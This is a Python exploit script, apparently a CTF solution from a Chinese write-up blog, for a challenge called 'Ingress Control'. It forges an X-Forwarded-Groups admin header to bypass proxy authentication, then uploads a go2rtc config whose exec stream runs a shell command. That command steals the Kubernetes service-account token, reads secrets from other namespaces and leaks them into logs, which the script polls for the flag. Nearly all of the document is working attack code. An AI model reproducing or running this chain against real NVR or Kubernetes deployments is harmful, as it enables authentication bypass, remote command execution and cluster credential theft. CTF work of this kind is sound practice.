from __future__ import annotations

import argparse
import json
import re
import time
import urllib.error
import urllib.parse
import urllib.request

EXPLOIT_CONFIG = r'''mqtt:
  enabled: false
  client_id: "{HOSTNAME}"

auth:
  enabled: false

proxy:
  header_map:
    user: x-forwarded-user
    role: x-forwarded-groups
  default_role: viewer
  separator: ','

go2rtc:
  log:
    format: text
    exec: debug
  streams:
    pwn: >-
      ${{INGRESS_UNUSED:exec:/bin/sh -c 'T=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token); C=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt; R=$(curl -fsS --cacert $C -H "Authorization: Bearer $T" https://kubernetes.default.svc:6443/api/v1/namespaces/edge-ns/secrets | jq -r ".items[1].data.token" | base64 -d); curl -fsS --cacert $C -H "Authorization: Bearer $R" https://kubernetes.default.svc:6443/api/v1/namespaces/camera-ns/secrets/fleet-attestation | jq -r ".data.payload" | base64 -d >&2'}}

tls:
  enabled: false

cameras:
  yard:
    enabled: false
    ffmpeg:
      inputs:
        - path: rtsp://127.0.0.1:65535/camera-not-connected
          roles: [detect]

version: 0.17-0
'''

ADMIN_HEADERS = {
    "X-Forwarded-Groups": "admin",
    "User-Agent": "Ingress-Control-Exp/1.0",
}

class Client:
    def __init__(self, base_url: str):
        self.base_url = base_url.rstrip("/")

    def request(
        self,
        path: str,
        *,
        data: bytes | None = None,
        headers: dict[str, str] | None = None,
        timeout: float = 20,
    ) -> tuple[int, bytes]:
        request_headers = dict(headers or {})
        method = "POST" if data is not None else "GET"
        request = urllib.request.Request(
            self.base_url + path,
            data=data,
            headers=request_headers,
            method=method,
        )
        try:
            with urllib.request.urlopen(request, timeout=timeout) as response:
                return response.status, response.read()
        except urllib.error.HTTPError as error:
            return error.code, error.read()

    def get_original_config(self) -> str:
        status, body = self.request("/api/config/raw", headers=ADMIN_HEADERS)
        if status != 200:
            raise RuntimeError(f"读取原始配置失败，HTTP {status}: {body!r}")

        text = body.decode("utf-8")
        try:
            decoded = json.loads(text)
        except json.JSONDecodeError:
            return text
        return decoded if isinstance(decoded, str) else text

    def save_config(self, config: str) -> None:
        headers = dict(ADMIN_HEADERS)
        headers["Content-Type"] = "text/plain"
        status, body = self.request(
            "/api/config/save?save_option=restart",
            data=config.encode("utf-8"),
            headers=headers,
            timeout=30,
        )
        if status != 200:
            raise RuntimeError(f"保存配置失败，HTTP {status}: {body!r}")

    def log_count(self) -> int:
        status, body = self.request("/api/logs/go2rtc")
        if status != 200:
            return 0
        try:
            return int(json.loads(body)["totalLines"])
        except (ValueError, KeyError, TypeError, json.JSONDecodeError):
            return 0

    def trigger_stream(self) -> None:
        query = urllib.parse.urlencode(
            {
                "paths": "rtsp://127.0.0.1:8554/pwn",
                "detailed": "true",
            }
        )
        self.request(f"/api/ffprobe?{query}", headers=ADMIN_HEADERS)

    def new_logs(self, start: int) -> bytes:
        query = urllib.parse.urlencode({"start": start})
        status, body = self.request(f"/api/logs/go2rtc?{query}")
        return body if status == 200 else b""

def solve(base_url: str) -> str:
    client = Client(base_url)
    original_config = client.get_original_config()
    first_new_line = client.log_count()
    flag: str | None = None

    try:
        client.save_config(EXPLOIT_CONFIG)
        time.sleep(3)

        deadline = time.monotonic() + 15
        while time.monotonic() < deadline:
            client.trigger_stream()
            logs = client.new_logs(first_new_line).decode("utf-8", errors="replace")
            match = re.search(r"flag\{[^}\r\n]+\}", logs)
            if match:
                flag = match.group(0)
                break
            time.sleep(0.75)
    finally:
        client.save_config(original_config)
        time.sleep(3)

    if flag is None:
        raise RuntimeError("未在新产生的 go2rtc 日志中找到 flag")
    return flag

def main() -> None:
    parser = argparse.ArgumentParser(description="Ingress Control exploit")
    parser.add_argument(
        "base_url",
        nargs="?",
        default="http://idhwjdak.nestctf.cyberpeace.cn:58080",
    )
    args = parser.parse_args()
    print(solve(args.base_url))

if __name__ == "__main__":
    main()
```

`flag{ElCOhwmlYpqnljfIPWVdSNmQ7f1VE9yfZf8hR0dU}`

---

[下一篇
TRX2026](/TRX2026/)

[按标签浏览全部文章](/tags/)
